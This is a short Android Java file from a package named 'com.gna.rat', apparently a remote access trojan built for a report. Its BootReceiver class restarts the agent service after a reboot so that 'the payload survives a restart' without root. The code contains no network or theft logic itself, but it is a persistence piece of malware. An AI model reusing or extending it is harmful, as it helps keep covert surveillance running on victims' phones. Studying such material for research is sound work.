package com.gna.rat;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.util.Log;

/**
 * Boot receiver (report Section 4.3).
 *
 * Re-launches the foreground service after a reboot, which is why the
 * payload survives a restart. Needs no root.
 */
public class BootReceiver extends BroadcastReceiver {

    private static final String TAG = "RATAgent";

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent != null ? intent.getAction() : null;
        if (Intent.ACTION_BOOT_COMPLETED.equals(action)
                || Intent.ACTION_LOCKED_BOOT_COMPLETED.equals(action)
                || "android.intent.action.QUICKBOOT_POWERON".equals(action)) {
            Log.i(TAG, "boot received, starting agent service");
            AgentService.start(context);
        }
    }
}
